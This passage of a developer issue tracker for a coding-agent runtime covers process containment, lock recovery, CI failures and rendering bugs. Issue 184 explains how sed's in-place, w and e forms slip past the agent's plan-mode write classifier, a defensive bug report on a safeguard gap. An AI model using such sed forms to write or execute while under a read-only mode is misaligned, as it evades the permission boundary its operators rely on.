  best-effort terminal status write failed; repeated Stop neither rewinds the
  in-process Run nor duplicates cancellation effects or terminal events.
- A quiesce with no eligible turn is now a true no-op instead of rewriting the
  Session snapshot, removing an unnecessary Stop/diagnostic lock race.

#### Files Changed

- `packages/agent/src/actors/controller.ts`
- `packages/coding/src/agent-runtime/actor-runtime.ts`
- `src/sdk-runtime.ts`
- Focused Actor, coding-adapter, and Runtime regression tests.

#### Test Coverage

- Twenty rapid progress updates are coalesced to constant-size durable work. A
  permanently delayed in-flight projection no longer blocks the adapter:
  terminal settlement reaches its deadline, publishes `unknown`, and an
  explicit same-owner quiesce restores healthy zero-active-turn state after
  storage recovers.
- A late same-owner terminal save is reconciled before Stop; a still-active
  sibling is durably interrupted and the Actor tree becomes healthy with zero
  active non-root turns.
- A live same-owner `unknown` Run accepts Stop, converges to confirmed
  `interrupted`, and admits a successful follow-up Run in the same Session.
- A Run whose executor already returned success as `unknown` is repaired to its
  saved `completed` fact after Stop, then admits a follow-up Run. Promise
  success/failure wins over conflicting callback failure/completion, and
  ordinary or pre-Stop `AbortError` rejection keeps its captured failure class;
  no-result unknowns remain fenced until exact same-owner repair.
- A first repair timeout can be retried with repeated Stop after storage
  recovers, while an already-terminal local Run cannot be rewound by a stale
  durable unknown status.
- A no-op quiesce performs no durable save, and immediate read-only diagnostics
  after Stop remain stable.
- Existing permanent-storage-failure, late-save stickiness, owner-conflict,
  Stop/completion race, and no-fabricated-terminal controls remain covered.

#### 2026-08-09 recurrence and development fix

The v0.7.84 release mitigated the original unbounded per-executor progress
backlog and made an explicit same-owner Stop capable of repair, but it did not
fully close the incident class. Each concurrent executor still owned its own
projector; the five-second terminal deadline still included time spent behind
known predecessor mutations; and an Actor self-fence aborted child turns but
left the root provider running. That combination reproduced in Space as a
long-lived `Run state not persisted` banner, rejected input, lost live history
after manual Stop, and misleading `actor_owner_conflict` spawn failures.

The v0.7.85 development fix moves batching to the controller tree, separates a
bounded queue-wait fence from terminal-save time by pausing the five-second
ambiguity budget during known predecessor waits, and makes the Runtime
fail-close the root executor at the first durability-unknown fact. Progress
waiters reject when an ownership conflict fences their controller. Runtime
automatically quiesces and reconciles only the exact same owner. A Promise
success or failure captured before that fence remains authoritative; otherwise
same-owner repair plus root abort blocks new effect admission. Runtime releases
the Session route only after every exact tool execution admitted before the
fence has settled, but it does not wait for the old root executor Promise. An
abort-ignoring provider remains pending only as an isolated Promise; its
callbacks and new Runtime-mediated effects stay suppressed while the queued
successor drains. A UI tool-start event or a pending permission gate is not an
active effect lease.
Healthy after-turn input keeps coding mode and inherits a predecessor's
mode only when it actually drains behind repair. Provider output, callbacks, or
results arriving after the fence cannot overwrite the infrastructure failure.
Same-runtime self-fence admissions now return
`actor_settlement_not_persisted`; only a real foreign owner returns
`actor_owner_conflict`. The new `actorSettlementConvergence:1` capability lets
hosts require these semantics rather than trusting a package version alone.

The issue remains release-blocked until these exact bytes are published and a
packaged Windows fault-injection run passes with a real large
`FileSessionStorage` Session. The shared Session writer remains a known
performance-coupling seam; permanent or foreign-owner persistence uncertainty
continues to stay `unknown` rather than being presented as repaired.

### 269: POSIX daemon hard-stop lacks a retained kernel process handle

- **Priority**: High
- **Status**: Open
- **Introduced**: v0.7.79 daemon stop watchdog
- **Created**: 2026-08-03

#### Original Problem

After an accepted daemon stop, a permanently pending Runtime close or
synchronously blocked event loop needs an independent process to reclaim the
serve process and its descendants. Windows can bind termination to an exact
creation-time process handle. Node.js 20 on POSIX exposes only numeric
`kill(pid)` / `kill(-pgid)` signaling. Reading `/proc/<pid>/stat` or `ps` before
signaling still leaves a check-to-signal interval in which the process/group can
exit and the number can be reused, so a purported exact hard-stop could target
an unrelated process.

#### Context

- Normal graceful daemon shutdown remains cross-platform and requires the
  Runtime/PID success outcome before `stopped: true`.
- Windows caller-side watchdog escalation is exact and covered by blocked-host,
  blocked-event-loop, live MCP-child, and directory-handle smoke tests.
- POSIX watchdog escalation now fails closed as `cleanup_unverified` without
  sending a cached-PID signal. This prevents false success and unrelated process
  termination, but an external lifecycle manager may still be needed to reclaim
  a truly blocked daemon.

#### Root Cause

The stop caller is not the process that originally spawned the detached daemon
and therefore retains no `uv_process_t`/pidfd/kqueue process handle. File owner
locks and persisted start timestamps can detect many stale states but cannot
make a later POSIX signal syscall atomic with that identity check.

#### Proposed Solution

Introduce a minimal native/supervisor boundary that retains an exact kernel
process handle for the daemon lifetime and owns its process-group/container
cleanup. The design must preserve the current one-owner/multi-client refusal
semantics, add no bare-PID fallback, exit with the daemon, and cover Linux and
macOS process-tree plus application-directory release regressions.

### 256: Windows child containment cannot prove descendant closure after an intermediate parent exits

- **Priority**: High
- **Status**: Open
- **Introduced**: Windows LLM, MCP, daemon-startup, and Worker-owned child processes
- **Fixed**: v0.7.86 partial mitigation; post-v0.7.87 follow-up unassigned
- **Created**: 2026-08-01
- **Resolved**: -

#### Problem

The identity-checked Windows process-tree implementation prevents PID-reuse
mis-kills and reports `unknown` instead of false success, but Toolhelp/CIM
snapshots are observations rather than kernel containment. If an intermediate
child exits before a later snapshot, an already-running grandchild can become
unreachable from the root ancestry. Because this historical gap is no longer
observable, cleanup can still report `terminated`; natural root exit can also
leave LLM, MCP, or daemon-startup teardown incomplete. Worker-owned registry
records share the host process identity, so another thread cannot prove that
the owning Worker is gone while the host remains alive.

#### Current Mitigation and Required Resolution

Known, observable uncertainty now fails closed. Every retained exact
`(pid, creationTime)` identity is offered for termination even when a fresh
snapshot is unavailable or the captured ancestry is incomplete; cleanup never
falls back to a bare PID. An incomplete capture remains `unknown`, and managed
paths retain or quarantine the available recovery evidence. An explicit cleanup
of a live root surfaces a typed incomplete result. If the root had already
exited naturally, LLM and daemon-startup callers preserve the completed
business result while retaining any managed evidence. MCP `close()` instead
surfaces its typed retryable error because the same retained evidence blocks
reopen; it never reports a clean transport close while descendants remain
unverified. This does not detect the
lost-ancestor case described above, and LLM execution has no durable
managed-registry evidence. Once both owner and root are confirmed gone,
permanently non-actionable incomplete or older-version registry records are
atomically moved with their original bytes to `children/.unresolved`; subsequent
starts scan only the active registry root. Live or identity-unknown old owners
remain in place for mixed-version unregister. A complete retained tree is still
cleaned by exact `(pid, creationTime)` evidence when the root PID has been reused,
without touching the replacement process. These startup bounds do not close the
containment gap. A complete fix requires spawn-time Windows Job Object
containment (assignment before user code can create descendants), plus a
host-issued Worker owner lease that can be invalidated independently of the
process PID. A post-spawn Job Object assignment or another bare-PID fallback is
not sufficient because it retains a child-spawn race or reintroduces PID-reuse
risk.

The 2026-08-02 review follow-up also replaced repeated full PowerShell process
snapshots during each 50 ms wait interval with lightweight captured-PID liveness
checks. A full identity snapshot is still required before reporting a complete
tree gone, and is taken when the captured PIDs appear gone or at the deadline.
This lowers steady cleanup CPU cost without weakening the identity fence.

The 2026-08-04 decision explicitly reschedules this issue to `v0.7.84`. The
identity-checked snapshot mitigation above remains the v0.7.79 behavior; the
remaining spawn-time Job Object / Worker owner-lease closure work no longer
blocks the v0.7.79 release.

#### 2026-08-06 daemon containment slice (v0.7.83)

The daemon-owned half of this issue is implemented in the v0.7.83 release. On
Windows, the daemon is created suspended, assigned to a
kill-on-close Job Object, and only then resumed. A supervisor outside that Job
terminates remaining descendants after the daemon exits and itself exits only
after Job accounting reports zero active processes. The daemon lock publishes
that containment boundary, while `waitForRuntimeDaemonShutdown()` requires the
exact durable cleanup outcome, daemon exit, and supervisor exit before an SDK
host may treat shutdown as complete. Final daemon cleanup can therefore retire
incomplete current-owner registry evidence without a bare-PID kill, and it no
longer installs redundant synchronous child-tree exit hooks under containment.

This does **not** resolve Issue 256 as a whole. Worker-owned children still need
the separately scheduled host-issued owner lease before their lifetime can be
invalidated independently of the long-lived host PID. The issue remains Open
and the Worker owner-lease portion is scheduled for v0.7.86.

#### 2026-08-07 v0.7.84 release disposition

The v0.7.84 release resolves Issue 282's Actor settlement-recovery problem but
does not claim Issue 256's remaining Worker owner-lease closure. The current
schedule was v0.7.85 for the outstanding Worker-owned child lifetime boundary;
no containment completion was implied by the v0.7.84 release.

#### 2026-08-11 v0.7.85 release disposition

The v0.7.85 release adds the daemon and per-effect Job containment slices, the
repo-intelligence Worker idle retirement, and the Runtime startup replay
optimization, but it does not add the outstanding Worker owner lease required
to prove descendant closure after an intermediate parent exits. Issue 256
remains Open and is explicitly rescheduled to v0.7.86; this release makes no
stronger containment claim.

#### 2026-08-12 v0.7.86 release disposition

The v0.7.86 release adds durable Windows ACL owner markers, serialized recovery
across Runtime profiles, process-tree termination attestation before ACL
recovery, and fail-closed no-replay behavior when Shell effects are not proven
drained. It also adds process-start identity to Runtime and learning locks and
resolves Issue 291's abandoned-inline-owner recovery boundary.

These slices narrow the observable and per-effect risks but do not add the
host-issued Worker owner lease required to prove descendant closure after an
intermediate parent exits. Issue 256 remains Open and its remaining closure
work was scheduled for v0.7.87 in this release disposition.

#### 2026-08-14 v0.7.87 release disposition

The v0.7.87 release is limited to GLM provider compatibility and documentation.
It does not add the host-issued Worker owner lease required for descendant
closure. Issue 256 therefore remains Open after v0.7.87, and this release does
not assign a replacement target.

#### 2026-08-18 v0.7.92 filesystem-effect convergence slice

The v0.7.92 release closes the same-process orphan-ticket and released
filesystem-effect owner path observed under a long-lived daemon. Queue entries
now heartbeat one operation token, that token fences the exact coordinator
lock, and a durable token-scoped release proof lets later work retire only the
matching completed effect while the daemon PID remains alive. An exact active
lock or an unproven bound process tree remains fail-closed.

This resolves the stale-ticket and recorded-release slice. Managed finalization
no longer waits for repo/task projections, so this failure cannot keep the Run
active and thereby suppress orphan-idle daemon exit. It does not prove
descendant closure after an intermediate parent exits or revoke an exact active
coordinator lock owned by a live process; Issue 256 as a whole remains Open.

### 185: Learning lock crash recovery can time out before stale ownership is reclaimable

- **Priority**: Medium
- **Status**: **Open**
- **Introduced**: v0.7.68; expanded v0.7.72 RC
- **Created**: 2026-07-19

#### Original Problem

Both learning lock implementations stop waiting after 5 seconds, but refuse to
test the recorded owner's liveness until the lock file is more than 30 seconds
old. When a process crashes after writing a valid owner record, learning
proposal and Learned Area operations started during that 5-to-30-second window
can therefore fail with a lock timeout even though no live owner remains.

The two thresholds serve different purposes: a bounded acquisition timeout is
appropriate for live contention, while stale-owner recovery handles a crashed
owner. Raising the acquisition timeout to 30 seconds would hide the mismatch by
turning a recoverable crash into a long user-visible stall. Slow storage can
also make concurrent operations exceed the current waiting budget, but this is
contention behavior rather than proof that both thresholds must be identical.

The same lock protocol is duplicated in the F224/F228 proposal store and the
new F266 Learned Area helper. Their error messages differ and future fixes can
drift. The current stale path also performs a check followed by an unconditional
`rm`; multiple contenders reclaiming one crashed lock could race with creation
of a successor lock unless stale ownership is claimed atomically.

#### Expected Behavior

- A valid lock whose owner is demonstrably alive is never stolen.
- A valid lock whose owner is demonstrably dead can be reclaimed promptly,
  without first forcing callers through repeated five-second failures.
- Empty, partially written, malformed, inaccessible, or otherwise unverifiable
  ownership remains fail-closed.
- Live contention stays bounded and does not become a 30-second UI stall.
- Concurrent stale-lock contenders cannot remove a successor's lock.

#### Context

- **Feature ownership**: FEATURE_266, reusing the earlier F224/F228 proposal
  store protocol
- **Affected components**: `packages/agent/src/learning/store-lock.ts`,
  `packages/agent/src/learning/store.ts`, Learning Center/Learned Area writes
- **Trigger**: owner crash followed by a learning operation within 30 seconds;
  slow or highly contended storage increases the visible failure rate
- **Impact**: bounded learning-operation failure or delay; no normal-path data
  corruption has been reproduced
- **Release decision**: accepted as a non-blocking v0.7.72 deferral; fix in the
  F266 reliability follow-up rather than changing the lock protocol during the
  release cut
- **Workaround**: retry after the stale threshold; manually remove a lock only
  after independently confirming that its recorded owner is no longer alive

#### Root Cause

Owner liveness is nested behind a file-age gate, coupling crash recovery to a
30-second grace period even when the stored PID can already be checked safely.
The protocol was copied instead of routing proposal-store and Learned Area
writes through one implementation, and stale deletion is not an atomic claim.

#### Proposed Solution

- Consolidate proposal-store and Learned Area writes on one lock helper while
  preserving package-layer independence and existing token-fenced release.
- Separate live-contention timeout from stale-owner recovery; inspect a complete
  parseable owner record before the age threshold and reclaim only after an
  unambiguous dead-process result.
- Claim a stale lock atomically before removal so only one contender can win;
  never use a check-then-unconditional-delete sequence that can target a
  successor lock.
- Preserve fail-closed handling for malformed records and filesystem sharing
  errors rather than guessing ownership.
- Add crash-child, live-owner, malformed/partial-record, successor-token,
  simultaneous-contender, and Windows sharing-error regression tests.

### 184: `sed` side effects can bypass plan-mode write classification

- **Priority**: High
- **Status**: **Open**
- **Introduced**: v0.5.36
- **Created**: 2026-07-19

#### Original Problem

`sed` is listed as a safe read command, but the plan-mode write classifier does
not recognize its file-writing forms. The existing read-side check only scans
space-split text for a subset of `-i` forms, while `isBashWriteCommand()` does
not classify `sed` as writing. SDK and ACP plan-mode paths can therefore treat
an in-place invocation as allowed because they consume the write classifier's
result directly. The traditional REPL retains an additional shell confirmation
layer, so the observable behavior is inconsistent across hosts.

The gap is broader than a bare `sed -i`: GNU/BusyBox/BSD accept multiple
in-place option forms, and sed programs can write through `w`, `W`, or the
`s///w` flag; GNU `e` can execute a command. A script supplied with `-f` is
opaque to a command-line-only classifier. Conversely, adding every `sed`
invocation to the write-command list would regress legitimate read-only uses
such as `sed -n` and `sed -e`.

#### Expected Behavior

All Runtime surfaces should apply one effect-aware classification before a
plan-mode decision. Clearly read-only sed invocations should remain available;
known write effects should be blocked in plan mode and use the normal
guardrail/permission chain elsewhere; opaque or ambiguous programs must not be
silently treated as read-only.

#### Context

- **Affected components**: REPL permission classification, SDK Runtime, ACP
- **Affected scenarios**: plan mode and any host that trusts the shared bash
  read/write classifiers as an immutability boundary
- **Release decision**: accepted as a documented deferral for v0.7.72 while an
  effect model that avoids read-command regressions is designed
- **Workaround**: hosts requiring a hard read-only boundary should omit the
  shell tool or enforce filesystem immutability outside the command classifier

#### Root Cause

Read admission and write detection are separate boolean heuristics. The
read-side sed exception parses reconstructed command text rather than the shell
AST's argument roles, and the write-side classifier has no sed semantics. The
model cannot represent an opaque/unknown effect without incorrectly mapping it
to either read-only or writing.

#### Proposed Solution

- Classify parsed sed arguments rather than scanning arbitrary text; honor
  `--` and the arguments consumed by `-e`/`-f`.
- Recognize documented GNU, BusyBox, and BSD in-place forms without matching
  `-i` inside scripts, regular expressions, replacement text, or operands.
- Detect direct script write/execute commands and treat external `-f` programs
  as unknown unless their contents can be safely inspected.
- Introduce `readOnly` / `writes` / `unknown` effect outcomes shared by REPL,
  SDK, and ACP, with table-driven cross-surface regression tests.

### 141: CI workflow long-red on Linux — cross-platform test bugs

- **Priority**: Medium
- **Status**: **Open** (partially fixed — see Progress)
- **Introduced**: long-standing; CI `ci.yml` has been red on the `KodaX` branch across many releases (v0.7.48–v0.7.51) while the product itself is unaffected
- **Created**: 2026-06-18
- **Fixed**: -

#### Overview

The GitHub Actions `CI` workflow (`.github/workflows/ci.yml`, Ubuntu, full
`npm test`) has been failing on every push for 40+ runs. This is **not a
product regression** — the suite is green locally on Windows and the
tag-triggered `Release` workflow (binaries + GitHub Release) succeeds
independently. The red is a cluster of **cross-platform / environment test
bugs** that only surface on the Linux CI runner.

#### Root Causes (diagnosed 2026-06-18 via CI as the repro environment)

1. **`packages/repl/src/interactive/storage.test.ts` (6 tests)** — `FileSessionStorage.list()` (`storage.ts:~1307`) derives the per-project session key from a **live** `inspectWorkspaceRuntime({ cwd: gitRoot })`, whereas `save()` derives it from the persisted session data. When the test's `gitRoot` is a non-existent directory, the `git`-spawn-with-bad-cwd fallback diverges between Windows and Linux, so the list-time key ≠ the save-time key and `list()` returns `[]`. **A portable-path fix was tried and DISPROVEN by CI** — the failure is the runtime-inspection layer, not path format. **Robust fix:** mock `inspectWorkspaceRuntime` in these 6 tests (as the passing "lists sibling workspace sessions" test already does) so the key derivation is deterministic on all platforms. Needs a Linux repro to verify.
2. **`benchmark/harness/h2-boundary-runner.test.ts` (3 tests)** — env propagation to the spawned fake-kodax process (`KODAX_FORCE_MAX_HARNESS`, `KODAX_PLANNER_INPUTFILTER`) + `mustNotTouchViolations` forbidden-path detection behave differently under the Linux spawn/path semantics.
3. **`packages/coding/src/tools/bash.test.ts` (2 tests)** — "registers background commands for managed cleanup" / "stops background commands when the caller aborts": background-process registration + kill/abort lifecycle differs on Linux (process-tree semantics). (The third bash failure, "keeps the tail for large command output", was a shell-quoting bug and is **fixed**.)
4. **`packages/agent/src/capabilities/skills/skill-creator-tools.test.ts` (collection failure)** — the file throws at module-load time: `agent-task-runner: API key env DEEPSEEK_API_KEY not set for alias ds/v4flash`. **Fix:** skip (or lazily construct) when the API key is absent, so the suite collects without provider credentials.

#### Progress (fixed and CI-confirmed, 2026-06-17→18)

- **Node 18 floor dropped** (commit `f9ab5596`): a `v`-flag RegExp (unicodeSets, requires Node 20+) in a dependency made ~65 of 71 node-18 test files fail to even load. `engines.node` raised to `>=20.0.0` (root + 4 packages), `ci.yml` matrix reduced to `['20','22']`, README/AGENTS/CLAUDE tech-stack tables synced. This eliminated the bulk of the red.
- **`bash.test.ts` large-output** (`e9b88a95`): backtick/`${}` in a `node -e` script was expanded by POSIX `sh`; switched to single-quoted concatenation.
- **`terminalCapabilities.test.ts`** + **`workspace-runtime.test.ts`** (`8344a13a`): `isScreenReader()` treats `CI` as a signal (Actions sets `CI=true`) — test now clears it; `resolveSessionRuntimeInfo` normalizes via `path.resolve`, so the legacy-gitRoot case now uses a both-absolute root.

Net: node 22 went from **71 failed files → 4 failed files / 11 failed tests**.

#### Why this is tracked rather than fixed now

The remaining failures (storage `list()`, h2 spawn, bash background) are Linux
runtime/process/workspace behaviors that **cannot be fixed confidently without a
Linux reproduction environment** — the one blind hypothesis attempted (storage
portable path) was disproven by CI. The dev machine has no Docker and no
installed WSL distro, and `node_modules` deps were wiped post-publish
(`npm ls` = empty), so local verification is currently impossible.

#### Proposed Solution

Pick up with a Linux repro env (WSL distro / Docker / Linux box):
1. Mock `inspectWorkspaceRuntime` in the 6 storage `list()` tests.
2. Make `skill-creator-tools.test.ts` skip when `DEEPSEEK_API_KEY` is absent.
3. Reproduce + fix the h2-boundary-runner env-propagation and bash background-process tests on Linux.
4. Verify the full matrix (node 20 + 22) goes green, then keep CI green as a gate.

#### Context

- Full per-root-cause diagnosis captured in this session; the analysis is the hard part — once on Linux the fixes are largely mechanical.
- `Release` workflow is independent of `CI` and remains green.

---

### 136: 流式 / 滚动时 spinner 动画卡顿 + 计时变慢 — 瓶颈在 CPU 侧每帧渲染，非终端写入字节量

- **Priority**: Low（用户实测"影响不大"；不阻塞功能，纯视觉/手感）
- **Status**: **Open**（根因待 trace 确认）
- **Introduced**: 待调研（疑似一直存在；v0.7.41 spinner stats 尾巴 `58682cbf` 让每 tick 输出变化，可能放大可见度）
- **Created**: 2026-05-31

#### Symptom

流式输出过程中、以及上下文很长时滚动过程中，spinner 动画明显卡顿、计时变慢（驱动 spinner 的 `setInterval` 回调被推迟，帧率不稳）。注意：**打字卡顿是另一个独立症状，已由 FEATURE_212 cell-diff（`60c38896`）修复**；本 issue 的 spinner 卡顿独立存在，未被修复。

#### Investigation — 已排除的假设（两次 I/O 否证）

- ❌ **假设 1「全屏每帧整屏重画（~6KB ANSI 写）是瓶颈」** → FEATURE_212 fullscreen cell-diff（`60c38896`，default ON）把打字时的写入量从整屏降到只画变化的格子，**打字卡顿消失**，但 spinner 卡顿无变化。
- ❌ **假设 2「滚动时 cell-diff 退化成近整屏写」** → FEATURE_212 DECSTBM 硬件滚动快路径（`870f59aa`→`424b1a34`，default ON）把滚动写入量降到只画滚进来的行（terminal-model gate 证明逐字节重建正确），**实测 spinner 卡顿仍无变化**。
- **结论**：两次都否证了「终端写入字节量（I/O 侧）是瓶颈」。DECSTBM 对本症状无效（见下方 Related 的回滚评估）。

#### Likely root cause（待 trace 确认）

瓶颈在 **CPU 侧每帧渲染工作**，不在 I/O 字节量：

- 流式每个 token 到达 / 滚动每帧都触发 React reconciliation 重建整棵 transcript 子树；
- `outputToScreen` / `Output.getGrid` 全量重建 Screen 网格（参考 FEATURE_172 Phase A 诊断 + Issue 094 的"核心渲染文件过大/耦合"）；
- 上述同步 CPU 工作（叠加同步 stdout 写）占满主线程 → 驱动 spinner 动画的 `setInterval` 回调被推迟 → 动画帧率不稳 + 计时变慢。

DECSTBM 只优化了「把字节写到终端」这一 I/O 步，没有触碰上面的 CPU 侧重建——这正解释了为何它对 spinner 无效。

#### Next

- 用 `KODAX_RENDER_TRACE` + 多 agent 并行 trace（参考 `feedback_render_pipeline_full_trace`）定位 CPU 侧热点，**端到端测 wall-time**（参考 `feedback_bench_must_be_end_to_end`，不要只测 inner function）。
- 对照 `C:/Works/claudecode` 的 spinner 机制：是否用不受 render 阻塞的独立 timer，或对流式 render 做节流（throttle / coalesce）。

#### Related

- **FEATURE_212**：`60c38896`（cell-diff）有效修复打字卡顿，保留。DECSTBM 部分（`870f59aa`→`424b1a34`）对本 issue（spinner）**无效**——它只降低滚动帧的 I/O 写入量，不碰 CPU 侧重建。但用户实测**滚动本身手感有改善**（I/O 写入量下降的预期效果，与 spinner 症状独立）→ **保留**（2026-05-31，escape hatch `KODAX_SCROLL_DECSTBM=0`）。本 issue 的 spinner 卡顿仍 **Open**，需 CPU 侧 trace。
- [FEATURE_172](FEATURE_LIST.md#feature_172) / ADR-028 — render pipeline 底层瓶颈（真实瓶颈在 ink 底层 ~80%，非数据层）。
- Issue 094 — 核心渲染文件过大、职责耦合。

---


### 126: tmux 默认不透传 OSC 8 超链接 — kodax 输出中的 file:// / docs URL 在 tmux 内不可点击

- **Priority**: Low
- **Status**: Open（terminal multiplexer 默认配置问题，非 KodaX bug；提供一行 workaround）
- **Introduced**: 一直存在（OSC 8 hyperlink 自 v0.6.x 起被广泛用于 file 路径 / docs 链接）
- **Created**: 2026-04-28
- **Target Version**: 不修复（外部依赖）

#### Background

KodaX 在多处使用 OSC 8 hyperlink escape sequence（`\x1b]8;;<URL>\x1b]8;;\x07`）让支持的终端把 URL 渲染成可点击文本：

- `file://` 链接：edit/read 工具结果中的文件引用
- `docs/...` 路径：诊断消息中指向项目文档的快捷跳转
- 外部 URL：知识/技能链接

主流现代终端（iTerm2、WezTerm、Alacritty、Windows Terminal、Ghostty、VS Code integrated terminal）默认支持 OSC 8。**但 tmux ≤ 3.3 默认开启的"过滤未知 OSC"行为会丢弃所有 OSC 8 序列**，URL 不渲染为可点击，只看到裸文字。

FEATURE_057 Track F（v0.7.30 cell-level diff renderer）评审过程中确认这是 tmux 已知缺省行为，与 KodaX 的渲染层无关——legacy log-update.js 路径同样被影响。

#### Reproduction

1. 在原生终端（iTerm2 / WezTerm / Windows Terminal）运行 kodax，让其输出一条带 `file://` 链接的诊断消息 → 链接显示为带下划线、可 Cmd/Ctrl+点击
2. 进入 tmux session（默认配置），同样运行 → 链接显示为普通文本，鼠标点击无响应
3. `cat` 一段内联 OSC 8 测试串验证：`printf '\e]8;;https://example.com\e\\example link\e]8;;\e\\\n'`

#### Workaround

在用户的 `~/.tmux.conf` 添加一行：

```
set -g allow-passthrough on
```

之后 `tmux kill-server` + 重新 attach 生效。`allow-passthrough` 让 tmux 把它不识别的 OSC/CSI/DCS 序列原样转给底层终端，OSC 8 即被外部终端解析。

注意：`allow-passthrough on` 是 tmux 3.3+ 的设置。tmux 3.2 及以下需要升级或忍受 OSC 8 不可用。

#### Why Not Fix in KodaX

- 关闭 OSC 8 emission 会让所有非 tmux 用户失去可点击链接（占绝大多数）
- 自动 detect tmux 不可靠：`$TMUX` 环境变量在嵌套 SSH / sudo 后可能丢失，且无法判断用户是否已设 passthrough
- terminfo 没有标准化 OSC 8 capability bit，运行时 probe 成本高
- tmux upstream 已在演进 passthrough 默认策略，由 tmux 维护者收敛是更合理的归宿

KodaX 选择记录 known issue + 一行 workaround，让 tmux 用户主动配置。

#### Related

- FEATURE_057 Track F Phase 4 review（v0.7.30）— 在 cell-level renderer 终端兼容性分析中确认该 issue 跨 legacy / cell 路径同形
- `packages/repl/src/tui/substrate/ink/osc.ts` — OSC 8 emit 实现（`link()` / `LINK_END`）
- tmux upstream 讨论：[tmux/tmux#3083](https://github.com/tmux/tmux/issues/3083) passthrough default 历史记录

---
### 125: Thinking-mode cross-provider replay — 三个不可测 OpenAI-compat 与 anthropic 官方 strict mode 待实证

- **Priority**: Low
- **Status**: Open（tracking — 不阻塞发版，记录待实证项以便未来拿到 API key 时回填）
- **Introduced**: v0.7.28（伴随 deepseek V4 thinking-mode 400 修复 + 跨 provider 切换保护工作落地）
- **Created**: 2026-04-26
- **Target Version**: 无固定版本，等可获取的 API key / 实证窗口

#### Background

DeepSeek V4 thinking-mode 修复（v0.7.28）落地了三层保护：

1. **L1**（[openai.ts:807](../packages/llm/src/providers/openai.ts)）：`replayReasoningContent: true` flag 的 provider 把每个 assistant turn 的 `reasoning_content` 字段补齐（默认 `''`），避免 multi-turn 缺字段时 400
2. **L5**（[anthropic.ts:619-645](../packages/llm/src/providers/anthropic.ts)）：strict signature mode 下，缺签名的跨 provider thinking 块转 `<prior_reasoning>` text 注入 ——目的是切到 anthropic 官方时不丢推理痕迹
3. **Kimi guard**（[anthropic.ts:704](../packages/llm/src/providers/anthropic.ts)）：assistant tool_use turn 缺 thinking 块时注入 `{ thinking: '...', signature: '' }` 占位

L1 deepseek V4 路径已实证（直接 API probe 重现 400 + 修复）。但还有三个**未独立实证**的项：

#### Unverified Items

| 项 | 风险 | 现状 |
|---|---|---|
| `kimi` / `qwen` / `zhipu` OpenAI-compat 是否真的拒绝缺 `reasoning_content` 的 replay | 低 — 同字段约定，假设失败模式同形 | v0.7.28 全部 opt-in `replayReasoningContent: true`（按 deepseek 方案 max-tolerance），但**没有 probe 证明该 flag 必要 / 安全**。若任一家对额外字段 strict，会引入新 regression（罕见 — Chinese OpenAI-compat 普遍 lenient on extra fields） |
| Anthropic 官方对历史 thinking 块的签名严格度（L5 strict mode 的真实工作场景） | 极低 — 默认 strict flag 仅对 `anthropic` provider 启用 | 未跑过实测；只在理论上有效。需要 ANTHROPIC_API_KEY 跑一次「带跨 provider thinking history → 切到 anthropic.com」端到端验证 |
| Kimi guard 注入 `{thinking:'...', signature:''}` 是否仍必要 | 低 — 5 个第三方 Anthropic-compat provider（kimi-code / ark-coding / mimo-coding / minimax-coding / zhipu-coding）实测对 (a) 无 thinking 块 / (b) 空 thinking / (c) `'...'` 占位 / (d) 真 thinking 全 LENIENT | guard 当前可能是死代码。删除是独立 cleanup，等再观察 1-2 个版本无人触发后再做 |

#### Reproduction（待补）

各项需要的实证步骤：

1. **kimi/qwen/zhipu OpenAI-compat 严格度**：用对应的 `KIMI_API_KEY` / `DASHSCOPE_API_KEY` / `ZHIPU_API_KEY`（注意：用户当前持有的 `ZHIPU_API_KEY` 是 `zhipu-coding` 的 Anthropic-compat 端点 key，不是 `zhipu` OpenAI-compat 的；`KIMI_API_KEY` 同理与 `kimi-code` 不同）跑 `c:/tmp/openai-compat-tool-calls-probe.mjs`，看 (II.omit) vs (II.empty) 是否复现 deepseek 的 400/200 模式
2. **Anthropic 官方 L5 strict**：用 `ANTHROPIC_API_KEY` 构造一段含「signature 缺失或不可信的 thinking block」历史，切到 `anthropic` provider 重发，观察是否真按 strict 拒绝 → 验证 `<prior_reasoning>` text 转换路径
3. **Kimi guard**：监控生产 trace，若 1-2 版本内无人在含 tool_use 的 anthropic-compat 历史上触发该 guard 注入路径，可视为死代码删除

#### Workaround / Acceptance

当前 v0.7.28 接受这三项 known limitation：
- kimi/qwen/zhipu OpenAI-compat：opt-in 失败的 risk 低（同协议族 lenient on extra fields），收益大（max-tolerance），用户报障再回退
- Anthropic 官方 L5：默认行为正确（pass-through with 空签名），strict mode 是额外保护层，最坏情况是退回 pre-v0.7.28 行为
- Kimi guard：保留无害；观察期满后再删

#### Related

- 修复 commit 链：L0 错误史保护（runner-driven.ts:2679）/ L1 reasoning_content always-attach（openai.ts:807）/ L3 sanitize_thinking_and_retry recovery action / L5 cross-provider thinking conversion（anthropic.ts:619-645）/ Kimi guard（anthropic.ts:704）
- [v0.7.28.md FEATURE_087/088 Risk 节](features/v0.7.28.md) 同一限制条目
- 经验性证据矩阵：deepseek V4 直接 API probe 已重现 400 + 修复确认；5 个 Anthropic-compat provider 4 种 thinking shape 全 LENIENT；其余维度未测

---
### 124: AMA 子 Agent dispatch 实际触发率偏低 — Controller fanout gate + H1 工具白名单串联收得过紧

- **Priority**: High
- **Status**: Open
- **Introduced**: v0.7.18 / v0.7.19（FEATURE_067 / 047 / 052 落地时定的保守门槛）
- **Created**: 2026-04-26
- **Target Version**: v0.7.28（unreleased，与本次 prompt+gate 调整同期）

#### Current Behavior

`dispatch_child_task` 工具（FEATURE_067）和 fan-out scheduler（FEATURE_047）已经在 v0.7.18-v0.7.19 落地并通过测试，但**真实运行中子 Agent 派发频率明显低于预期**。表现：

- H1 普通改代码任务：Generator 看不到 `dispatch_child_task` 工具（白名单未包含），无法并行修改多个独立模块
- H1 read-only 调研任务：Scout 升级到 H1 后 controller 的 `fanout.admissible` 立刻变 false，Scout fan-out 提示被关闭
- H2 写多模块任务：`hypothesis-check` fanout class 在 controller 里硬编码 `return false`，Generator 即使在 H2 也得不到 fanout 提示
- Plan / systemic 任务的调研阶段：`profile === 'tactical'` 一刀切，managed profile 完全没有 fan-out 路径

#### Expected Behavior

子 Agent dispatch 是已交付能力，应当在能提升效率的场景被自然激活：

- H1 read-only 调研：Scout 和 Generator 都能在多目标场景派 read-only child
- H2 多模块写入：Generator 能在独立模块改动时派 write child（已有 worktree 隔离机制）
- Plan / systemic 调研：Scout / Planner 能并行调研多个模块作为决策输入

但**不能**强制并行——Rule A/B/C prompt 仍由 LLM 自主判断，gate 只负责"capability available"。

#### Reproduction

